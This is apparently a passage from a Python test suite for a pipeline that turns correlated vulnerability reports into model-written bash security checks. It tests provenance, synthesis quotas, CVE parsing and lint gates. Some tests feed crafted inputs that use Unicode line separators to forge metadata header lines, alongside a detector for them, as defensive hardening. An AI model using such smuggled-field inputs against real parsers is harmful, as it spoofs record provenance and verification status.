            summary = self.synthesize.process_candidate(record, dry_run=False)
        self.assertTrue(summary["ok"])
        self.assertTrue(summary["files_written"])
        return summary

    def _orchestrate(self, correlated: list[dict]) -> list[tuple[str, dict]]:
        corr = self.tmp / "correlated.json"
        corr.write_text(json.dumps({"candidates": correlated}))
        seen: list[tuple[str, dict]] = []

        def capture(check: Path, meta: dict, *_a: object, **_k: object) -> dict:
            seen.append((check.name, meta))
            return {"outcome": "captured"}

        argv = ["orchestrate.py", "--positive-corpus", "p", "--negative-corpus", "n",
                "--correlated", str(corr), "--max-candidates", "50"]
        with (
            patch.object(self.orchestrate, "CANDIDATES_DIR", self.cands),
            patch.object(self.orchestrate, "SUMMARY_FILE", self.tmp / "summary.json"),
            patch.object(self.orchestrate, "process_candidate", side_effect=capture),
            patch.object(sys, "argv", argv),
        ):
            self.assertEqual(self.orchestrate.main(), 0)
        return seen

    def test_each_check_gets_a_provenance_sidecar_holding_its_record(self) -> None:
        rec = _corr("CVE-2024-4242", ["kev"], 0.9, standalone=False, proactive_only=False)
        for f in self._synthesize(rec)["files_written"]:
            sidecar = self.cands / f"{Path(f).stem}.provenance.json"
            self.assertTrue(sidecar.is_file(), f"no provenance sidecar for {Path(f).name}")
            self.assertEqual(json.loads(sidecar.read_text()), rec)

    def test_a_standalone_candidate_never_borrows_another_records_provenance(self) -> None:
        kev = _corr("CVE-2024-1234", ["kev"], 0.95, standalone=False, proactive_only=False)
        dl = _corr("defillama:cve-2024-1234 finance:1700000000", ["defillama_hacks"], 0.65, standalone=True)
        self._synthesize(dl)
        seen = self._orchestrate([kev, dl])
        self.assertTrue(seen)
        for name, meta in seen:
            self.assertEqual(meta["merged_sources"], ["defillama_hacks"], name)
            self.assertTrue(meta["standalone_only"], name)

    def test_a_candidate_with_no_sidecar_has_unknown_provenance(self) -> None:
        kev = _corr("CVE-2024-1234", ["kev"], 0.95, standalone=False, proactive_only=False)
        (self.cands / "700-cve-2024-1234-strict.sh").write_text("#!/bin/bash\n")
        seen = self._orchestrate([kev])
        self.assertEqual(len(seen), 1)
        self.assertFalse(seen[0][1].get("merged_sources"), "an unmatched file inherited a record's sources")

    def test_a_corrupt_sidecar_has_unknown_provenance(self) -> None:
        kev = _corr("CVE-2024-1234", ["kev"], 0.95, standalone=False, proactive_only=False)
        (self.cands / "700-cve-2024-1234-strict.sh").write_text("#!/bin/bash\n")
        (self.cands / "700-cve-2024-1234-strict.provenance.json").write_text('["kev"]')
        seen = self._orchestrate([kev])
        self.assertFalse(seen[0][1].get("merged_sources"))

    def test_cve_ids_that_are_prefixes_of_each_other_keep_their_own_provenance(self) -> None:
        short = _corr("CVE-2024-1234", ["nvd"], 0.95, standalone=False, proactive_only=False)
        long_ = _corr("CVE-2024-12345", ["kev"], 0.90, standalone=False, proactive_only=False)
        self._synthesize(short)
        self._synthesize(long_)
        seen = self._orchestrate([short, long_])
        self.assertGreaterEqual(len(seen), 2)
        for name, meta in seen:
            want = "CVE-2024-12345" if "12345" in name else "CVE-2024-1234"
            self.assertEqual(meta["canonical_id"], want, name)

    def test_a_standalone_or_proactive_only_record_is_never_corroborated(self) -> None:
        gates = {
            "_gate_sandbox": {"pass": True, "validator_version": "0.3.0", "reasons": []},
            "_gate_validate": {"pass": True, "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}, "corpus_hashes": {}},
            "_gate_adversarial": {"passes": True, "rounds": 1, "transcript_hash": "abc", "synth_model": "m", "adv_model": "o"},
        }
        cases = (
            ({"merged_sources": ["kev"], "standalone_only": True}, "would-hold:unverified"),
            ({"merged_sources": ["kev"], "proactive_only": True}, "would-hold:unverified"),
            ({"merged_sources": ["kev"], "standalone_only": False, "proactive_only": False}, "would-promote"),
            ({"merged_sources": ["kev"]}, "would-promote"),
        )
        for meta, expected in cases:
            check = self.tmp / "700-cve-2026-9999-strict.sh"
            check.write_text("#!/bin/bash\n: <<'PRESTON_META'\nschema_version: 1\nid: P-700\nPRESTON_META\n")
            (self.tmp / "attestations").mkdir(exist_ok=True)
            with (
                patch.object(self.orchestrate, "_gate_sandbox", return_value=gates["_gate_sandbox"]),
                patch.object(self.orchestrate, "_gate_validate", return_value=gates["_gate_validate"]),
                patch.object(self.orchestrate, "_gate_adversarial", return_value=gates["_gate_adversarial"]),
                patch.object(self.orchestrate, "ATTESTATIONS", self.tmp / "attestations"),
            ):
                summary = self.orchestrate.process_candidate(
                    check, {"canonical_id": "CVE-2026-9999", **meta},
                    self.tmp / "c.tar.gz", self.tmp / "c.tar.gz", dry_run=True,
                )
            self.assertEqual(summary["outcome"], expected, f"meta={meta}")


class SynthesisBudgetTests(unittest.TestCase):
    """Each synthesis spends model budget. A record must be synthesized once, and records that
    nothing else corroborates may take only a small share of the slots in a run."""

    def setUp(self) -> None:
        os.environ.pop("ANTHROPIC_API_KEY", None)
        import synthesize  # type: ignore[import-not-found]

        self.synthesize = synthesize
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.root = Path(self._td.name)
        for tier in ("accepted", "proposed"):
            (self.root / "checks" / "community" / tier).mkdir(parents=True)

    def _hold(self, tier: str, record: dict, number: int = 700, body: str = 'record "PASS" "P-x" "ok"') -> Path:
        name, content = self.synthesize._render_check_file(
            record, {"name": "strict", "bash_body": body, "rationale": "r"}, number)
        path = self.root / "checks" / "community" / tier / name
        path.write_text(content)
        return path

    def _run(self, records: list[dict], *extra: str) -> list[str]:
        import contextlib
        import io

        corr = self.root / "correlated.json"
        corr.write_text(json.dumps({"candidates": records}))
        seen: list[str] = []

        def capture(candidate: dict, dry_run: bool = False) -> dict:
            seen.append(candidate["canonical_id"])
            return {"ok": True, "canonical_id": candidate["canonical_id"], "variants_count": 0}

        argv = ["synthesize.py", "--correlated", str(corr), "--min-confidence", "0.4", *extra]
        with (
            patch.object(self.synthesize, "ROOT", self.root),
            patch.object(self.synthesize, "process_candidate", side_effect=capture),
            patch.object(sys, "argv", argv),
            contextlib.redirect_stdout(io.StringIO()),
        ):
            self.assertEqual(self.synthesize.main(), 0)
        return seen

    def test_a_record_held_in_the_proposed_tier_is_not_synthesized_again(self) -> None:
        held = _corr("defillama:7481", ["defillama_hacks"], 0.65, standalone=True)
        fresh = _corr("defillama:7482", ["defillama_hacks"], 0.65, standalone=True)
        self._hold("proposed", held)
        self.assertEqual(self._run([held, fresh]), ["defillama:7482"])

    def test_a_record_already_accepted_is_not_synthesized_again(self) -> None:
        done = _corr("CVE-2024-1111", ["kev"], 0.9)
        self._hold("accepted", done)
        self.assertEqual(self._run([done, _corr("CVE-2024-2222", ["kev"], 0.8)]), ["CVE-2024-2222"])

    def test_a_cve_id_that_is_a_prefix_of_a_held_one_is_still_synthesized(self) -> None:
        self._hold("accepted", _corr("CVE-2024-12345", ["kev"], 0.9))
        short = _corr("CVE-2024-1234", ["kev"], 0.9)
        self.assertEqual(self._run([short, _corr("CVE-2024-12345", ["kev"], 0.9)]), ["CVE-2024-1234"])

    def test_held_ids_match_regardless_of_case(self) -> None:
        self._hold("proposed", _corr("cve-2024-1234", ["reddit", "mastodon"], 0.6, proactive_only=True))
        self.assertEqual(self._run([_corr("CVE-2024-1234", ["reddit", "mastodon"], 0.6, proactive_only=True)]), [])

    def test_only_the_rendered_header_counts_as_a_held_id(self) -> None:
        # A generated body that spells out someone else's id must not suppress that incident.
        self._hold("proposed", _corr("CVE-2024-0001", ["kev"], 0.9),
                   body='# canonical_id=CVE-2099-0001; sources=[kev]\nrecord "PASS" "P-x" "ok"')
        self.assertEqual(self._run([_corr("CVE-2099-0001", ["kev"], 0.9)]), ["CVE-2099-0001"])

    def test_standalone_records_take_a_quota_of_the_slots_not_all_of_them(self) -> None:
        recs = [_corr(f"CVE-2024-{i:04d}", ["kev"], 0.9 - i / 100) for i in range(1, 4)]
        recs += [_corr(f"defillama:{i}", ["defillama_hacks"], 0.65, standalone=True) for i in range(12)]
        seen = self._run(recs, "--max", "5")
        self.assertEqual(sum(1 for s in seen if s.startswith("defillama:")), 1, seen)
        self.assertEqual([s for s in seen if s.startswith("CVE-")], ["CVE-2024-0001", "CVE-2024-0002", "CVE-2024-0003"])

    def test_unused_slots_are_not_handed_to_standalone_records(self) -> None:
        recs = [_corr(f"defillama:{i}", ["defillama_hacks"], 0.65, standalone=True) for i in range(12)]
        self.assertEqual(len(self._run(recs, "--max", "5")), 1)

    def test_the_quota_scales_with_the_slot_count(self) -> None:
        recs = [_corr(f"defillama:{i}", ["defillama_hacks"], 0.65, standalone=True) for i in range(12)]
        self.assertEqual(len(self._run(recs, "--max", "10")), 2)

    def test_corroborated_records_take_slots_before_standalone_ones(self) -> None:
        two_proactive = _corr("CVE-2024-7777", ["reddit", "mastodon"], 0.5, proactive_only=True)
        standalone = [_corr(f"defillama:{i}", ["defillama_hacks"], 0.65, standalone=True) for i in range(3)]
        seen = self._run([*standalone, two_proactive], "--max", "2")
        self.assertEqual(seen[0], "CVE-2024-7777")
        self.assertEqual(len(seen), 2)

    def test_a_proposed_id_is_synthesized_again_once_an_authoritative_source_corroborates_it(self) -> None:
        # Held from proactive text alone; KEV lists the CVE later. Skipping it would keep a real vulnerability
        # in the unverified tier forever, and would let anyone pre-seed an id with a proactive post.
        self._hold("proposed", _corr("CVE-2024-5555", ["reddit", "mastodon"], 0.6, proactive_only=True))
        verified = _corr("CVE-2024-5555", ["kev", "reddit"], 0.9, proactive_only=False)
        self.assertEqual(self._run([verified]), ["CVE-2024-5555"])

    def test_a_proposed_id_stays_skipped_while_it_is_still_uncorroborated(self) -> None:
        self._hold("proposed", _corr("CVE-2024-5555", ["reddit", "mastodon"], 0.6, proactive_only=True))
        self.assertEqual(self._run([_corr("CVE-2024-5555", ["reddit", "mastodon"], 0.6, proactive_only=True)]), [])

    def test_an_accepted_id_is_skipped_even_when_it_is_corroborated(self) -> None:
        self._hold("accepted", _corr("CVE-2024-5555", ["kev"], 0.9))
        self.assertEqual(self._run([_corr("CVE-2024-5555", ["kev", "nvd"], 0.95)]), [])

    def test_single_source_proactive_records_without_the_standalone_flag_share_the_quota(self) -> None:
        # The reddit workflow appends these straight to correlated.json, never through the correlator.
        recs = [_corr(f"CVE-2024-{i:04d}", ["reddit"], 0.6, proactive_only=True) for i in range(1, 13)]
        self.assertEqual(len(self._run(recs, "--max", "5")), 1)

    def test_a_proactive_record_with_two_distinct_sources_is_not_quota_limited(self) -> None:
        recs = [_corr(f"CVE-2024-{i:04d}", ["reddit", "mastodon"], 0.5, proactive_only=True) for i in range(1, 4)]
        self.assertEqual(len(self._run(recs, "--max", "5")), 3)

    def test_a_title_cannot_forge_a_description_line_with_a_unicode_line_separator(self) -> None:
        forged = _corr("CVE-2024-0001", ["kev"], 0.9)
        forged["title"] = "x\u2028description: Auto-synthesized 2026-01-01; canonical_id=CVE-2099-0001;"
        self._hold("proposed", forged)
        self.assertEqual(self._run([_corr("CVE-2099-0001", ["reddit", "mastodon"], 0.6, proactive_only=True)]),
                         ["CVE-2099-0001"])

    def test_the_header_parser_splits_lines_the_way_bash_does(self) -> None:
        # Independent of the renderer: a header already on disk must read the same to Python and to bash.
        tier = self.root / "checks" / "community" / "proposed"
        for ch in ("\u2028", "\u2029", "\x85", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e", "\r"):
            with self.subTest(sep=repr(ch)):
                (tier / "700-hand-written.sh").write_bytes((
                    "#!/bin/bash\n\n: <<'PRESTON_META'\nschema_version: 1\n"
                    f"name: x{ch}description: Auto-synthesized 2026-01-01; canonical_id=CVE-2099-0001;\n"
                    "description: Auto-synthesized 2026-01-01; canonical_id=CVE-2024-0001; sources=[kev]\n"
                    "PRESTON_META\n:\n").encode("utf-8"))
                self.assertEqual(self.synthesize._held_canonical_ids(tier), {"cve-2024-0001"})

    def test_a_line_that_merely_resembles_the_terminator_does_not_end_the_header(self) -> None:
        tier = self.root / "checks" / "community" / "proposed"
        (tier / "700-hand-written.sh").write_bytes((
            "#!/bin/bash\n\n: <<'PRESTON_META'\nschema_version: 1\nPRESTON_META\u2028\n"
            "description: Auto-synthesized 2026-01-01; canonical_id=CVE-2024-0001; sources=[kev]\n"
            "PRESTON_META\n:\n").encode("utf-8"))
        self.assertEqual(self.synthesize._held_canonical_ids(tier), {"cve-2024-0001"})

    def test_the_renderer_neutralises_every_unicode_line_separator(self) -> None:
        for ch in ("\u2028", "\u2029", "\x85", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e", "\x00"):
            with self.subTest(sep=repr(ch)):
                out = self.synthesize._sanitize_meta_field(f"a{ch}b")
                self.assertNotIn(ch, out)
                self.assertEqual(len(out.splitlines()), 1)


class CorrelatorIdentifierTests(unittest.TestCase):
    """One definition of a CVE id, shared by every record whatever its case or neighbours."""

    def _extract(self, text: str) -> str | None:
        from correlator import _extract_cve  # type: ignore[import-not-found]

        return _extract_cve({"title": text, "description": "", "raw": {}})

    def test_a_lowercase_cve_id_is_recognised_and_normalised(self) -> None:
        self.assertEqual(self._extract("poc for cve-2024-1234 released"), "CVE-2024-1234")

    def test_mixed_case_ids_from_two_sources_corroborate_each_other(self) -> None:
        from correlator import correlate  # type: ignore[import-not-found]

        def rec(source: str, sid: str, text: str) -> dict:
            return {"source": source, "source_id": sid, "title": text, "description": "", "confidence": 0.5,
                    "proactive": True, "fetched_at": "2026-05-08T10:00:00Z", "raw": {}}

        with tempfile.TemporaryDirectory() as td:
            qd = Path(td)
            (qd / "a.json").write_text(json.dumps([rec("reddit", "r1", "cve-2024-1234 exploit")]))
            (qd / "b.json").write_text(json.dumps([rec("mastodon", "m1", "CVE-2024-1234 in the wild")]))
            out = correlate(qd)
        self.assertEqual([c["canonical_id"] for c in out], ["CVE-2024-1234"])
        self.assertEqual(out[0]["merged_sources"], ["mastodon", "reddit"])

    def test_a_longer_number_is_not_truncated_into_a_different_id(self) -> None:
        self.assertEqual(self._extract("CVE-2024-123456789"), "CVE-2024-123456789")

    def test_an_id_glued_to_other_letters_is_not_an_id(self) -> None:
        self.assertIsNone(self._extract("XCVE-2024-1234 and cve-2024-12"))


class CorroborationTests(unittest.TestCase):
    """Synthesize decides what to skip and orchestrate decides what ships as verified. They must ask one definition."""

    def test_synthesize_and_orchestrate_share_one_definition(self) -> None:
        import corroboration  # type: ignore[import-not-found]
        import orchestrate  # type: ignore[import-not-found]
        import synthesize  # type: ignore[import-not-found]

        self.assertIs(orchestrate.is_corroborated, corroboration.is_corroborated)
        self.assertIs(synthesize.is_corroborated, corroboration.is_corroborated)
        self.assertIs(synthesize.is_single_signal, corroboration.is_single_signal)

    def test_is_corroborated(self) -> None:
        from corroboration import is_corroborated  # type: ignore[import-not-found]

        for meta, want in (
            ({"merged_sources": ["kev"]}, True),
            ({"merged_sources": ["ghsa", "reddit"]}, True),
            ({"source": "nvd"}, True),
            ({"merged_sources": ["reddit"]}, False),
            ({"merged_sources": ["kev"], "standalone_only": True}, False),
            ({"merged_sources": ["kev"], "proactive_only": True}, False),
            ({}, False),
        ):
            self.assertEqual(is_corroborated(meta), want, meta)

    def test_is_single_signal(self) -> None:
        from corroboration import is_single_signal  # type: ignore[import-not-found]

        for meta, want in (
            ({"standalone_only": True, "merged_sources": ["defillama_hacks"]}, True),
            ({"proactive_only": True, "merged_sources": ["reddit"]}, True),
            ({"proactive_only": True, "merged_sources": ["reddit", "reddit"]}, True),
            ({"proactive_only": True, "merged_sources": []}, True),
            ({"proactive_only": True, "merged_sources": ["reddit", "mastodon"]}, False),
            ({"proactive_only": False, "merged_sources": ["kev"]}, False),
            ({"merged_sources": ["kev"]}, False),
            ({}, False),
        ):
            self.assertEqual(is_single_signal(meta), want, meta)


def _headers_with_hidden_line_boundary(paths: list[Path]) -> list[Path]:
    """Check files whose PRESTON_META block holds a character other than newline or tab that some reader treats as a
    line boundary or control character (str.splitlines() splits on VT, FF, FS, GS, RS, NEL, U+2028 and U+2029, and
    universal-newline reading turns a lone CR into a break), where bash sees one longer line."""
    import re

    hidden = re.compile("[\x00-\x08\x0b-\x1f\x7f\x85  ]")
    block = re.compile(r": <<'PRESTON_META'\n(.*?)\nPRESTON_META\n", re.S)
    found = []
    for p in paths:
        m = block.search(p.read_bytes().decode("utf-8", errors="replace"))
        if m and hidden.search(m.group(1)):
            found.append(p)
    return found


class HeaderIntegrityTests(unittest.TestCase):
    """Several tools read a check's PRESTON_META header with different line splitting. The renderer removes every
    hidden line boundary at the source, which closes the vector for all of them at once; this is what keeps the
    other readers (promotion notifier, AI add-on, candidate validator) safe to leave alone."""

    def test_the_guard_detects_a_hidden_boundary(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            clean, forged = Path(td) / "clean.sh", Path(td) / "forged.sh"
            clean.write_text("#!/bin/bash\n: <<'PRESTON_META'\nname: x\nPRESTON_META\n:\n")
            forged.write_text("#!/bin/bash\n: <<'PRESTON_META'\nname: x description: forged\nPRESTON_META\n:\n")
            self.assertEqual(_headers_with_hidden_line_boundary([clean, forged]), [forged])

    def test_no_committed_check_header_holds_a_hidden_line_boundary(self) -> None:
        files = sorted(ROOT.glob("checks/**/*.sh")) + sorted(ROOT.glob("ai-addon/**/*.sh"))
        self.assertGreater(len(files), 1000)
        self.assertEqual(_headers_with_hidden_line_boundary(files), [])


class LintGateTests(unittest.TestCase):
    """One model-written check that shellcheck rejects used to fail the workflow's lint step after orchestrate had
    already promoted the run's other checks, discarding all of them (run 48720280803: SC2034 on an unused variable).
    The same lint is now a per-candidate gate, so that check alone is rejected and routed to the retry queue."""

    def setUp(self) -> None:
        os.environ.pop("ANTHROPIC_API_KEY", None)
        import orchestrate  # type: ignore[import-not-found]
        import synthesize  # type: ignore[import-not-found]

        self.orchestrate, self.synthesize = orchestrate, synthesize
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.tmp = Path(self._td.name)
        self.cands = self.tmp / "candidates"
        self.cands.mkdir()

    def _render(self, body: str, number: int = 700) -> Path:
        # Rendered the way production renders them, so the metadata is complete.
        name, content = self.synthesize._render_check_file(
            _corr("CVE-2026-9999", ["kev"], 0.9),
            {"name": "strict", "bash_body": body, "rationale": "r"}, number)
        path = self.cands / name
        path.write_text(content)
        return path

    CLEAN = 'hits=$(grep -rn "CVE" "${SOURCE_DIR:-.}" 2>/dev/null | head -5)\nif [[ -n "$hits" ]]; then record "FAIL" "P-700" "found"; else record "PASS" "P-700" "none"; fi'
    UNUSED = 'hits2=$(grep -rn "SQL" "${SOURCE_DIR:-.}" 2>/dev/null | head -50)\n' + CLEAN

    @unittest.skipUnless(shutil.which("shellcheck"), "shellcheck not installed")
    def test_a_clean_check_passes_the_lint_gate(self) -> None:
        res = self.orchestrate._gate_lint(self._render(self.CLEAN))
        self.assertTrue(res["pass"], res)
        self.assertEqual(res["shellcheck"], "run")

    @unittest.skipUnless(shutil.which("shellcheck"), "shellcheck not installed")
    def test_an_unused_variable_fails_the_lint_gate(self) -> None:
        res = self.orchestrate._gate_lint(self._render(self.UNUSED))
        self.assertFalse(res["pass"])
        self.assertTrue(any("SC2034" in r for r in res["reasons"]), res)

    def test_a_check_without_required_metadata_fails_the_lint_gate(self) -> None:
        bare = self.cands / "700-bare-strict.sh"
        bare.write_text("#!/bin/bash\n: <<'PRESTON_META'\nschema_version: 1\nid: P-700\nPRESTON_META\n" + self.CLEAN + "\n")
        res = self.orchestrate._gate_lint(bare)
        self.assertFalse(res["pass"])
        self.assertTrue(any(r.startswith("lint-check:") for r in res["reasons"]), res)

    def test_a_missing_shellcheck_is_reported_not_silently_passed(self) -> None:
        with patch.object(shutil, "which", return_value=None):
            res = self.orchestrate._gate_lint(self._render(self.CLEAN))
        self.assertIn("not installed", res["shellcheck"])

    def _process(self, check: Path, lint: dict) -> dict:
        gates = {
            "_gate_sandbox": {"pass": True, "validator_version": "0.3.0", "reasons": []},
            "_gate_validate": {"pass": True, "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}, "corpus_hashes": {}},
            "_gate_adversarial": {"passes": True, "rounds": 1, "transcript_hash": "abc", "synth_model": "m", "adv_model": "o"},
        }
        calls: list[str] = []

        def tracked(name: str):
            def fn(*_a: object, **_k: object) -> dict:
                calls.append(name)
                return gates[name]
            return fn

        (self.tmp / "attestations").mkdir(exist_ok=True)
        with (
            patch.object(self.orchestrate, "_gate_sandbox", side_effect=tracked("_gate_sandbox")),
            patch.object(self.orchestrate, "_gate_lint", return_value=lint),
            patch.object(self.orchestrate, "_gate_validate", side_effect=tracked("_gate_validate")),
            patch.object(self.orchestrate, "_gate_adversarial", side_effect=tracked("_gate_adversarial")),
            patch.object(self.orchestrate, "ATTESTATIONS", self.tmp / "attestations"),
            patch.object(self.orchestrate, "RETRY_QUEUE", self.tmp / "retry"),
        ):
            summary = self.orchestrate.process_candidate(
                check, {"canonical_id": "CVE-2026-9999", "merged_sources": ["kev"]},
                self.tmp / "c.tar.gz", self.tmp / "c.tar.gz", dry_run=True)
        summary["_calls"] = calls
        return summary

    def test_a_lint_failure_rejects_that_candidate_before_any_model_spend(self) -> None:
        check = self._render(self.CLEAN)
        summary = self._process(check, {"pass": False, "reasons": ["shellcheck: SC2034"]})
        self.assertEqual(summary["outcome"], "rejected:lint")
        self.assertEqual(summary["_calls"], ["_gate_sandbox"], "validate/adversarial must not run for a lint failure")
        self.assertTrue((self.tmp / "retry" / check.name).is_file())

    def test_a_lint_pass_continues_to_the_remaining_gates(self) -> None:
        summary = self._process(self._render(self.CLEAN), {"pass": True, "reasons": []})
        self.assertEqual(summary["_calls"], ["_gate_sandbox", "_gate_validate", "_gate_adversarial"])
        self.assertEqual(summary["outcome"], "would-promote")

    def test_the_run_log_shows_each_candidates_lint_verdict_and_the_reasons_for_a_rejection(self) -> None:
        # Outcome counts alone read the same with or without the gate, and the summary JSON is not kept anywhere.
        import contextlib
        import io

        for name in ("700-a-strict.sh", "701-b-strict.sh", "702-c-strict.sh"):
            (self.cands / name).write_text("#!/bin/bash\n")
        corr = self.tmp / "correlated.json"
        corr.write_text(json.dumps({"candidates": []}))
        results = {
            "700-a-strict": {"outcome": "promoted", "lint": {"pass": True, "reasons": []}},
            "701-b-strict": {"outcome": "rejected:lint",
                             "lint": {"pass": False, "reasons": ["shellcheck: SC2034 hits2 appears unused"]}},
            "702-c-strict": {"outcome": "rejected:sandbox"},
        }

        def fake(check: Path, *_a: object, **_k: object) -> dict:
            return {"check_id": check.stem, **results[check.stem]}

        argv = ["orchestrate.py", "--positive-corpus", "p", "--negative-corpus", "n",
                "--correlated", str(corr), "--max-candidates", "9"]
        out = io.StringIO()
        with (
            patch.object(self.orchestrate, "CANDIDATES_DIR", self.cands),
            patch.object(self.orchestrate, "SUMMARY_FILE", self.tmp / "summary.json"),
            patch.object(self.orchestrate, "process_candidate", side_effect=fake),
            patch.object(sys, "argv", argv),
            contextlib.redirect_stdout(out),
        ):
            self.assertEqual(self.orchestrate.main(), 0)
        lines = out.getvalue().splitlines()
        self.assertIn("  700-a-strict: promoted (lint pass)", lines)
        self.assertIn("  701-b-strict: rejected:lint (lint FAIL) -- shellcheck: SC2034 hits2 appears unused", lines)
        self.assertIn("  702-c-strict: rejected:sandbox (lint n/a)", lines)

    def test_one_failing_candidate_does_not_stop_the_others_in_a_run(self) -> None:
        good, bad = self._render(self.CLEAN, 700), self._render(self.CLEAN, 701)
        outcomes = {}
        for check in (bad, good):
            lint = {"pass": check is good, "reasons": [] if check is good else ["shellcheck: SC2034"]}
            outcomes[check.name] = self._process(check, lint)["outcome"]
        self.assertEqual(sorted(outcomes.values()), ["rejected:lint", "would-promote"])
